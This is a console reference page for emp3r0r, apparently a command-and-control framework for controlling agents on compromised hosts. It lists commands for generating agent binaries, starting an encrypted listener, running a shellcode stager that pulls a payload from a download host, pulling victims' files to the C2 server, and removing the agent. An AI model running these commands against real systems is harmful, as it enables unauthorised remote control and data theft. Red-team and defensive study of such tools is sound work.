# Console Interface

The emp3r0r console is a powerful command-line interface based on [Cobra](https://github.com/spf13/cobra) and [Reeflective Console](https://github.com/reeflective/console). It provides tab completion, history, and a structured command hierarchy.

## Navigation and Help

- **Tab Completion**: Press `TAB` to auto-complete commands, file paths, and options.
- **Help**: Type `help` or `?` to see available commands. Type `help <command>` for specific command usage.
- **Exit**: Type `exit`, `quit`, or `q` to leave the console.

## Core Commands

| Command               | Description                                                             |
| :-------------------- | :---------------------------------------------------------------------- |
| `ls_targets`          | List all connected agents.                                              |
| `target <id/tag>`     | Select an active agent to interact with.                                |
| `ls_modules`          | List all available modules.                                             |
| `<module_name>`       | Run a module directly as a root command with flags.                     |
| `search <keyword>`    | Search for a module by keyword.                                         |
| `generate`            | Generate a new agent binary. Use flags like `--type`, `--arch`, `--cc`. |
| `debug --level <0-3>` | Set the debug logging level.                                            |

## Module Commands

Module commands are literal root commands. Use `TAB` to complete module names and flags.

Examples:

```bash
listener --payload /tmp/agent --listener http_aes_compressed --port 8080 --compression on --passphrase my_secret_key
shellcode_stager --DOWNLOAD_HOST 10.0.0.10 --DOWNLOAD_PORT 8080
```

Use `--help` on any module command to view its flags and descriptions.

## File System Commands

These commands operate on the **selected agent's** file system.

| Command                            | Description                                      |
| :--------------------------------- | :----------------------------------------------- |
| `ls [dir]`                         | List directory contents.                         |
| `cd <dir>`                         | Change working directory.                        |
| `pwd`                              | Print working directory.                         |
| `cat <file>`                       | Display file contents.                           |
| `rm <file>`                        | Remove a file or directory.                      |
| `mkdir <dir>`                      | Create a directory.                              |
| `cp <src> <dst>`                   | Copy a file on the remote system.                |
| `mv <src> <dst>`                   | Move/rename a file on the remote system.         |
| `get --path <remote_path>`         | Download a file from the agent to the C2 server. |
| `put --src <local> --dst <remote>` | Upload a file from the C2 server to the agent.   |

## Network Commands

| Command      | Description                                      |
| :----------- | :----------------------------------------------- |
| `net_helper` | Show network interfaces and routes on the agent. |

## System Commands

| Command      | Description                              |
| :----------- | :--------------------------------------- |
| `ps`         | List running processes.                  |
| `kill <pid>` | Terminate a process.                     |
| `suicide`    | Remove the agent from the target system. |

## Tips

- **Context Awareness**: The prompt changes to reflect the selected agent and current working directory.
- **History**: Use Up/Down arrows to navigate command history.
- **Shortcuts**: Many commands have aliases (e.g., `ls_targets` might have a shorter alias, check `help`).
